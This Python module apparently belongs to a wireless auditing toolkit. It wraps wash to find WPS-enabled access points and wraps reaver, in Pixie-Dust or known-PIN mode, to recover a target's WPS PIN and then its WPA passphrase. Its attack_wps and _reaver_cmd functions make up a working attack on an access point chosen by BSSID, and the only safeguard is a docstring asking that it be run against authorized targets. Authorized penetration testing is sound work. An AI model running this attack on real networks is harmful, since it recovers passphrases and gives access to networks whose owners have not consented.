"""WPS discovery (wash) and auditing (reaver, Pixie-Dust or known PIN).

WPS remains a high-value audit target on older or misconfigured APs: a single
recovered PIN can reveal the WPA passphrase. Scanning is passive; the attack
phase is explicit and must only be run against authorized targets.
"""

from __future__ import annotations

import re
from dataclasses import dataclass

from utils import (
    ToolError,
    require_linux,
    require_root,
    require_tool,
    run,
    run_partial,
    which,
)

_ANSI_RE = re.compile(r"\x1b\[[0-9;]*m")
_ROW_RE = re.compile(
    r"([0-9A-Fa-f]{2}(?::[0-9A-Fa-f]{2}){5})\s+"
    r"(\d+)\s+"
    r"(-?\d+(?:\.\d+)?)\s+"
    r"([0-9.]+)\s+"
    r"(Yes|No)\S*\s+"
    r"(\S+)\s+"
    r"(.*)"
)
_PIN_RE = re.compile(r"WPS\s+PIN\s*:\s*'?([^'\r\n]+)'?", re.IGNORECASE)
_KEY_RE = re.compile(r"WPA\s+PSK\s*:\s*'?([^'\r\n]+)'?", re.IGNORECASE)


@dataclass
class WpsNetwork:
    bssid: str
    channel: int
    signal: int
    wps: str
    locked: bool
    vendor: str
    essid: str


@dataclass
class WpsResult:
    bssid: str
    pin: str | None
    key: str | None
    output: str


def scan_wps(
    interface: str,
    duration: int = 20,
    channel: int | None = None,
) -> list[WpsNetwork]:
    """Scan for WPS-enabled APs with wash."""
    require_linux("WPS scan")
    require_root("WPS scan")
    require_tool("wash")

    seconds = max(1, int(duration))
    wash_args = ["wash", "-i", interface]
    if channel:
        wash_args += ["-c", str(channel)]

    proc = run(
        ["timeout", "--signal=INT", "--kill-after=5s", str(seconds), *wash_args],
        check=False,
        timeout=seconds + 20,
    )
    text = _ANSI_RE.sub("", f"{proc.stdout or ''}\n{proc.stderr or ''}").replace("\r", "\n")

    found: dict[str, WpsNetwork] = {}
    for raw in text.split("\n"):
        match = _ROW_RE.search(raw.strip())
        if not match:
            continue
        bssid = match.group(1).upper()
        network = WpsNetwork(
            bssid=bssid,
            channel=int(match.group(2)),
            signal=int(float(match.group(3))),
            wps=match.group(4),
            locked=match.group(5).strip().lower() == "yes",
            vendor=match.group(6).strip(),
            essid=match.group(7).strip(),
        )
        previous = found.get(bssid)
        if previous is None or network.signal > previous.signal:
            found[bssid] = network

    networks = sorted(found.values(), key=lambda net: net.signal, reverse=True)
    return networks


def print_table(networks: list[WpsNetwork]) -> None:
    if not networks:
        print("No WPS-enabled networks found.")
        return

    print(f"{'#':>3}  {'BSSID':17}  {'CH':>3}  {'SIGNAL':>7}  {'WPS':>4}  {'LOCK':<5}  {'VENDOR':<12}  ESSID")
    print("-" * 92)
    for index, net in enumerate(networks, 1):
        signal = f"{net.signal} dBm" if net.signal < 0 else f"{net.signal}%"
        print(
            f"{index:>3}  {net.bssid:17}  {net.channel:>3}  {signal:>7}  "
            f"{net.wps:>4}  {'yes' if net.locked else 'no':<5}  {net.vendor:<12}  "
            f"{net.essid or '<hidden>'}"
        )


def _parse(output: str) -> tuple[str | None, str | None]:
    output = _ANSI_RE.sub("", output)
    pin_match = _PIN_RE.search(output)
    key_match = _KEY_RE.search(output)
    pin = pin_match.group(1).strip() if pin_match else None
    key = key_match.group(1).strip() if key_match else None
    return pin, key


def _reaver_cmd(
    interface: str,
    bssid: str,
    channel: int | None,
    pin: str | None,
    pixie: bool,
    max_attempts: int | None,
) -> list[str]:
    args = ["reaver", "-i", interface, "-b", bssid, "-vv"]
    if channel:
        args += ["-c", str(channel)]
    if max_attempts:
        args += ["-g", str(max_attempts)]
    if pin:
        args += ["-p", pin]
    elif pixie:
        args.append("-K")
    return args


def attack_wps(
    interface: str,
    bssid: str,
    channel: int | None = None,
    pin: str | None = None,
    pixie: bool = True,
    timeout: float = 300,
    max_attempts: int | None = None,
    follow_up: bool = True,
) -> WpsResult:
    """Run reaver against one AP.

    With ``pixie`` the offline Pixie-Dust attack is attempted first. If it
    reveals the PIN but not the PSK, reaver is automatically re-run with that
    PIN (``follow_up``) to recover the passphrase.
    """
    require_linux("WPS attack")
    require_root("WPS attack")
    require_tool("reaver")

    if pixie and not pin and which("pixiewps") is None:
        raise ToolError(
            "Pixie-Dust needs 'pixiewps'. Install it (apt install pixiewps) or "
            "supply --wps-pin to run a PIN-based attack."
        )

    cmd = _reaver_cmd(interface, bssid, channel, pin, pixie, max_attempts)
    _, output = run_partial(cmd, timeout=timeout)
    recovered_pin, key = _parse(output)

    if follow_up and recovered_pin and not key:
        second = _reaver_cmd(
            interface,
            bssid,
            channel,
            recovered_pin,
            pixie=False,
            max_attempts=max_attempts,
        )
        _, extra = run_partial(second, timeout=timeout)
        output = f"{output}\n\n--- follow-up with recovered PIN ---\n{extra}"
        _, key = _parse(extra)
        if not key:
            key = _parse(output)[1]

    return WpsResult(bssid=bssid, pin=recovered_pin, key=key, output=output)
